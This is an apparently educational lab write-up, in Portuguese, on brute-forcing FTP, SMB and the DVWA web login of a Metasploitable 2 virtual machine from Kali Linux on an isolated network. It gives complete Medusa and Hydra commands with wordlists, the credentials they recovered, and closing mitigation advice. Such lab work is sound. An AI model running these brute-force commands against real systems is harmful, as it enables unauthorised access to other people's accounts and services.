# Brute Force com Medusa - DIO

## Objetivo
Realizar ataques de força bruta controlados em laboratório isolado,
contra os serviços FTP, SMB e a aplicação DVWA do Metasploitable 2.

## Ambiente
- VirtualBox
- Kali Linux (atacante): 192.168.56.103
- Metasploitable 2 (alvo): 192.168.56.101
- Rede: Host-Only (192.168.56.0/24), isolada da rede doméstica e da internet

> Obs: no VirtualBox novo foi necessário ativar o modo Expert
> nas configurações da VM para exibir a opção Host-Only.

## Reconhecimento
ping -c 3 192.168.56.101
nmap -sV 192.168.56.101

Portas relevantes: 21/FTP, 80/HTTP (DVWA), 139 e 445/SMB (Samba).

## Wordlists
users.txt: msfadmin, user, admin, ftp
pass.txt: 123456, password, msfadmin, admin, 12345

## 1. FTP com Medusa
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp
Resultado: msfadmin / msfadmin

## 2. SMB com Medusa
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M smbnt
Resultado: msfadmin / msfadmin (ADMIN$ - Access Allowed)

## 3. DVWA
Tentativa com Medusa web-form:
medusa -h 192.168.56.101 -u admin -P pass.txt -M web-form -m FORM:"dvwa/login.php" -m FORM-DATA:"post?username=&password=&Login=Login" -m DENY-SIGNAL:"Login failed"

O módulo retornou erro 302, pois o DVWA responde ao login com
redirecionamento (Location: login.php em caso de falha e
Location: index.php em caso de sucesso), confirmado com curl -i.

Como alternativa foi utilizado o Hydra:
hydra -l admin -P pass.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=login.php" -f
Resultado: admin / password, validado acessando o DVWA pelo navegador.

## Conclusão
Senhas fracas e padrão permitem acesso indevido a FTP, SMB e
aplicações web. Medidas de mitigação: senhas fortes, bloqueio
após tentativas, autenticação multifator e desativar serviços
desnecessários.

## Aviso
Testes realizados apenas em laboratório isolado, para fins educacionais.
